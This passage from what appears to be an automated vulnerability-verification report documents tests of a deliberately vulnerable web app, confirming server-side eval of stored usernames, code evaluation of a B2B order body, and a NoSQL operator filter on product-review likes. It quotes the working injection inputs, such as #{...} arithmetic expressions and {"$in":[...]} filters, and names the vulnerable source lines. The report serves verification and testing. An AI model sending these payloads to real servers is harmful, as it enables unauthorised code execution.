Experiment without proof: the controls stopped at step 17, where control 'true #1' was refused (HTTP 403)
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Questions returned to the test agent within the existing limits.
QA interpretation from review 1. Step 13 (observed). Sending id as {"$in":[own-id]} after liking the same review with account-1 returned 403 'Not allowed', which only occurs after findOne succeeds and likedBy check runs — suggestive the operator filter matched, but not a clean boolean pair since the baseline already consumed the like.
QA interpretation from review 1. Step 17 (open). Second attempt (fresh review XwueECwKmmnkkqPvN, still account-1) hit the same already-liked block; no completed matched/unmatched pair against an unliked review was produced within the identity/budget used.

Both boolean-control attempts (steps 12-13 and 16-17) failed only because the same identity (account-1) had already liked the target review in the baseline step, so the 403 'Not allowed' branch was hit before the _id match could be distinguished from a real negative. A second identity (account-2) was available but never used to get a fresh 'not yet liked' state on the same review ids, which would let the $in/$nin boolean pair complete without needing new review ids.
Follow-up question: Can you repeat the $in/$nin boolean experiment on the same review ids using account-2 (which has not yet liked either review), so the 403 vs 404 distinction is tested without running into the already-liked state that blocked the previous two attempts?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 38
  path: /profile
  hypothesis: 'Setting username to a #{...} expression via POST /profile causes server-side eval executed on subsequent
    GET /profile, proven by arithmetic evaluation reflected in the rendered profile page.'
```

**Test agent's explanation** (not proof)

```text
The arithmetic boolean experiment confirms server-side eval of the stored username at GET /profile. Setting username to #{3862*6013} vs #{3862+6013} produced stable, distinct response lengths matching the arithmetic result's digit-length difference, reproduced twice with a second independent pair (#{3862*6014}/#{3862+6014}), and both differed from the plain baseline. This proves the #{...} content is evaluated server-side as JavaScript (eval), consistent with the CWE-95 finding at userProfile.ts:65.
```

**Other observations** (not verified)

```text
Control-character probe (steps 3-34) did not trigger a distinguishable engine error for any metacharacter set, so proof relied on the arithmetic-evaluation technique rather than an engine-error signal.
Pug compile error (status 500) occurred for raw '#{' without closing brace, consistent with template compilation behavior but not used as proof.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 38
  path: /profile
  hypothesis: 'Stored username matching #{code} is evaluated with eval server-side when rendering /profile, allowing
    arithmetic code execution as the application.'
```

**Test agent's explanation** (not proof)

```text
The username field stored via POST /profile is passed through eval() when rendering GET /profile, as shown in routes/userProfile.ts:65. A boolean injection experiment setting username to #{global.vrf1f97cfb3=1,(7211*3973)} vs #{global.vrf1f97cfb3=1,(7211+3973)} produced stable, distinct response lengths across two repeated true/false pairs, matching the computed arithmetic results (multiplication vs addition) exactly as predicted by server-side eval execution, confirming code execution as the application.
```

**Other observations** (not verified)

```text
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: If body.orderLinesData is evaluated server-side via notevil/vm, sending an arithmetic expression should
    return a computed value proving code evaluation, vs a non-expression baseline that errors or returns differently.
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on orderLinesData showed that syntax-breaking metacharacters (${, {{, <%, #{) produced backend engine errors while their balanced counterparts did not consistently (notably $ vs ${ cleanly distinguished: break raised engine_error=true, balance raised engine_error=false, reproduced twice at steps 3/4 and 11/12). This demonstrates that the submitted orderLinesData value is parsed and evaluated as code by the backend (notevil/vm), not treated as inert data, confirming the code-evaluation injection at routes/b2bOrder.ts:23. The proof_ready signal at step 19 explicitly confirmed proof holds on these control steps.
```

**Other observations** (not verified)

```text
A follow-up attempt to extract a computed arithmetic value via expression_template failed because the template's baseline itself caused a 500 (notevil syntax mismatch), so direct value-return proof was not obtained; the confirmation rests on the control-character engine-error asymmetry probe instead.
No sandbox escape or resource exhaustion was demonstrated; only that attacker-controlled syntax reaches the eval sink and is interpreted as code, consistent with the finding's description that the sandbox is not a robust boundary.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 8
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 42
  path: /profile
  hypothesis: 'Username value is passed to eval() when wrapped as #{...}, so sending an arithmetic expression should
    execute server-side code evaluation instead of being treated as literal text, proving CWE-1336 class injection.'
```

**Test agent's explanation** (not proof)

```text
The username field is passed through eval() when wrapped in #{...} syntax before being rendered via pug template compilation. Boolean injection controls confirm this: sending username=#{ 3818*3050 } produced a response length of 5111 (true class), while username=#{ 3818+3050 } produced 5107 (false class, matching baseline length pattern), consistently reproduced across two independent pairs of true/false controls (3818*3051 vs 3818+3051), proving server-side evaluation of attacker-controlled input as executable code (CWE-1336).
```

**Other observations** (not verified)

```text
Control-character probe (${, {{, <%, #{) did not raise backend engine errors since eval() failures are caught and produce a 500 only for malformed #{ without closing brace, not a generic engine error signature
The vulnerable code path requires the usernameXssChallenge config flag to be enabled, which was confirmed to be in effect for this target instance
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-input-compiled-as-template-source-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>
